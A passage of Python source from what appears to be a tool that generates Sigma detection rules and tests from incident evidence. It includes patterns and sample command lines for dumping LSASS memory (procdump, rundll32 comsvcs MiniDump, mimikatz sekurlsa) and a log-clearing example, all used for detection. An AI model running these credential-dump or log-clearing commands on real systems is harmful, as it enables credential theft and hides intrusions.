                      ("Listing logs", "wevtutil.exe", "wevtutil el"),
                      ("Another program with the same words", "logtool.exe", "logtool.exe cl Security")],
    },
}


def _command_line_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                            events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    spec = _CMD_SPECS[mapping.rule_id]
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and str(e.process_name or "").lower() in spec["exes"] and e.command_line]
    if not hits:
        # A finding carried only by a Windows Security event (for example 1102, log cleared) is a different log source.
        if any(e.event_key in keys and e.source_type == "windows_security" and e.source_event_id != "4688" for e in events):
            return None, "LOGSOURCE_NOT_CATALOGUED"
        return None, "NO_TEMPLATE"
    names = list(spec["selections"])
    rule = _rule(
        case_id, mapping, title=spec["title"], description=spec["description"] + " Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={**({} if spec.get("own_images") else {"selection_image": {"Image|endswith": ["\\" + x for x in spec["exes"]]}}),
                   **spec["selections"],
                   "condition": spec.get("condition") or " and ".join(["selection_image"] + names)},
        falsepositives=list(spec["falsepositives"]),
    )
    ev = next((e for e in hits if rule_matches(rule, {"Image": SYS32 + e.process_name, "CommandLine": str(e.command_line)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    exe, cmd = spec["positive"]
    tests = [{"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
              "event": {"Image": SYS32 + str(ev.process_name), "CommandLine": str(ev.command_line)}},
             {"name": "Another form of the same behaviour", "kind": "positive", "from_evidence": False,
              "event": {"Image": SYS32 + exe, "CommandLine": cmd}}]
    tests += [{"name": n, "kind": "negative", "from_evidence": False,
               "event": {"Image": (SYS32 if x.lower() in spec["exes"] else "C:\\Program Files\\Vendor\\") + x, "CommandLine": c}}
              for n, x, c in spec["negatives"]]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": spec["behaviour"], "indicator": False, "evidence": [ev], "victim_values": victim}, None


def _lsass_dump_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                          events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """The three command forms EP-T1003.001-DUMP-COMMAND recognises, as one rule. Shows the command, not a successful dump."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.command_line]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping,
        title="Command to Dump LSASS Memory",
        description="Candidate from case evidence: a command that dumps the memory of lsass.exe, where Windows keeps logon "
                    "credentials: procdump aimed at lsass, rundll32 calling comsvcs MiniDump, or the mimikatz sekurlsa syntax. "
                    "It shows the command was run, not that a dump succeeded. Not covered: renamed tools, lsass named only "
                    "by its process id in a procdump command, and the comsvcs export called by ordinal (#24). Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_procdump": {"Image|endswith": ["\\procdump.exe", "\\procdump64.exe"], "CommandLine|contains": "lsass"},
            "selection_rundll32": {"Image|endswith": "\\rundll32.exe"},
            "selection_comsvcs": {"CommandLine|contains": "comsvcs"},
            "selection_minidump": {"CommandLine|contains": "minidump"},
            "selection_sekurlsa": {"CommandLine|contains": "sekurlsa::"},
            "condition": "selection_procdump or (selection_rundll32 and selection_comsvcs and selection_minidump) or selection_sekurlsa",
        },
        falsepositives=["Administrators or support staff capturing an lsass dump for a crash investigation"],
    )
    ev = next((e for e in hits if rule_matches(rule, {"Image": SYS32 + str(e.process_name or ""), "CommandLine": str(e.command_line)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    tests = [
        {"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
         "event": {"Image": SYS32 + str(ev.process_name or ""), "CommandLine": str(ev.command_line)}},
        {"name": "The comsvcs MiniDump form", "kind": "positive", "from_evidence": False,
         "event": {"Image": SYS32 + "rundll32.exe", "CommandLine": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\out.dmp full"}},
        {"name": "Procdump capturing a web server process", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Tools\\procdump64.exe", "CommandLine": "procdump64.exe -ma w3wp.exe C:\\Dumps\\w3wp.dmp"}},
        {"name": "Rundll32 loading comsvcs for something else", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "rundll32.exe", "CommandLine": "rundll32.exe comsvcs.dll,DllRegisterServer"}},
        {"name": "An editor opening a document about lsass", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "notepad.exe", "CommandLine": "notepad.exe C:\\Notes\\lsass-hardening.txt"}},
    ]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": "credential_dumping", "indicator": False, "evidence": [ev], "victim_values": victim}, None


_TEMPLATES = {
    "MAP-T1547.001-REGISTRY-RUN-KEY": _registry_candidate,
    "MAP-T1566.002-LINK-THEN-DNS": _domain_candidate,
    "EP-T1047-WMI-PROVIDER-SPAWN": _wmi_spawn_candidate,
    "EP-T1204.002-OFFICE-SPAWNS-INTERPRETER": _office_spawn_candidate,
    "EP-T1105-CERTUTIL-DOWNLOAD": _certutil_download_candidate,
    "MAP-T1098.003-CLOUD-ROLE-ASSIGNED": _cloud_role_candidate,
    **{rule_id: _command_line_candidate for rule_id in _CMD_SPECS},
    "EP-T1003.001-DUMP-COMMAND": _lsass_dump_candidate,
}


def eligibility(verdict: str, reason_codes: list[str]) -> Optional[str]:
    """Owner decision 2026-12-02: insufficient or contradictory evidence gets no rule."""
    if verdict == "insufficient":
        return "INSUFFICIENT_EVIDENCE"
    if any(c.startswith("CONTRADICTORY_EVIDENCE") for c in reason_codes):
        return "CONTRADICTORY_EVIDENCE"
    return None


def _fp_assessment(rule: dict[str, Any], tests: list[dict[str, Any]], victim_values: list[str], indicator: bool) -> dict[str, Any]:
    values = [str(v).lower() for sel in rule["detection"].values() if isinstance(sel, dict)
              for vs in sel.values() for v in (vs if isinstance(vs, list) else [vs])]
    risks = list(rule["falsepositives"])
    constants = sorted({v for v in victim_values if v and v in values})  # a victim value copied as a rule value
    if constants:
        risks.append("Contains values unique to this machine or user; it may not catch the same behaviour elsewhere.")
    short = [v for v in values if len(v.strip("\\. ")) < 4]
    if short:
        risks.append("Very short match values can match far more than intended.")
    negatives = [t for t in tests if t["kind"] == "negative"]
    if indicator:
        band = "UNKNOWN"
        risks.append("Indicator rule: it matches only this value and should be reviewed and retired when stale.")
    elif constants or short:
        band = "HIGH_RISK"
    else:
        band = "LOWER_RISK_UNMEASURED"
    return {"band": band, "risks": risks, "benign_examples_tried": len(negatives),
            "benign_examples_matched": sum(1 for t in negatives if t["matched"]), "statement": NOT_EFFECTIVENESS}


def _evidence_ref(o: Any) -> dict[str, Any]:
    """Reference to the preserved record behind a canonical observation or a SIEM/Sysmon event."""
    if hasattr(o, "event_key"):
        return {"evidence_id": str(o.event_key), "evidence_type": o.evidence_type or f"{o.source_type} event {o.source_event_id}",
                "source_system": o.source_type, "raw_sha256": o.raw_sha256}
    return {"evidence_id": str(o.key), "evidence_type": o.evidence_type, "source_system": o.source_system, "raw_sha256": o.raw_sha256}


def detection_candidates(case_id: str, result: Any) -> dict[str, Any]:
    """Candidates and abstentions for every rule-matched finding of a deterministic investigation result."""
    candidates: list[dict[str, Any]] = []
    abstentions: list[dict[str, Any]] = []
    seen_rules: dict[str, dict[str, Any]] = {}
    seen_abstentions: set[tuple[str, str]] = set()
    for index, analysis in enumerate(result.incidents):
        verdict = analysis.assessment.verdict.value
        reasons = list(analysis.assessment.reason_codes)
        by_key = {o.key: o for o in analysis.observations}
        for mapping in analysis.mitre:
            finding = {"incident": index + 1, "technique_id": mapping.technique_id, "technique_name": mapping.technique_name,
                       "rule_id": mapping.rule_id, "verdict": verdict}
            code = eligibility(verdict, reasons) or _ABSTAIN_BY_RULE.get(mapping.rule_id)
            built = None
            if code is None:
                template = _TEMPLATES.get(mapping.rule_id)
                if template is None:
                    code = "NO_TEMPLATE"
                else:
                    evidence = [by_key[k] for k in mapping.evidence_keys if k in by_key]
                    built, code = template(case_id, mapping, evidence, list(analysis.observations), tuple(analysis.events))
            if built is None:
                if (mapping.rule_id, code) not in seen_abstentions:
                    seen_abstentions.add((mapping.rule_id, code))
                    abstentions.append({**finding, "reason_code": code, "explanation": ABSTAIN_TEXT[code]})
                continue
            rule = built["rule"]
            text = serialize(rule)
            if text in seen_rules:  # the same rule from another incident: keep that incident's evidence, not a second copy
                first = seen_rules[text]
                known = {e["evidence_id"] for e in first["evidence"]}
                first["evidence"] += [r for r in (_evidence_ref(o) for o in built["evidence"] if o is not None) if r["evidence_id"] not in known]
                if index + 1 not in first["also_in_incidents"] and index + 1 != first["incident"]:
                    first["also_in_incidents"].append(index + 1)
                continue
            validation = validate_rule(yaml.safe_load(text))
            tests = []
            for t in built["tests"]:
                matched = validation["passed"] and rule_matches(rule, t["event"])
                tests.append({**t, "matched": matched, "passed": matched == (t["kind"] == "positive")})
            fp = _fp_assessment(rule, tests, built["victim_values"], built["indicator"])
            ok = validation["passed"] and all(t["passed"] for t in tests)
            candidates.append({
                **finding,
                "behaviour": built["behaviour"],
                "indicator_rule": built["indicator"],
                "state": "VALIDATED" if ok else "DRAFT",
                "rule": rule,
                "sigma_yaml": text,
                "rule_sha256": hashlib.sha256(text.encode("utf-8")).hexdigest(),
                "validation": validation,
                "tests": tests,
                "false_positive_assessment": fp,
                "evidence": [_evidence_ref(o) for o in built["evidence"] if o is not None],
                "limitation": mapping.limitation,
                "also_in_incidents": [],
            })
            seen_rules[text] = candidates[-1]
    return {"schema": "detection-candidates-v1", "generator": GENERATOR_VERSION, "candidates": candidates,
            "abstentions": abstentions, "statement": NOT_EFFECTIVENESS}
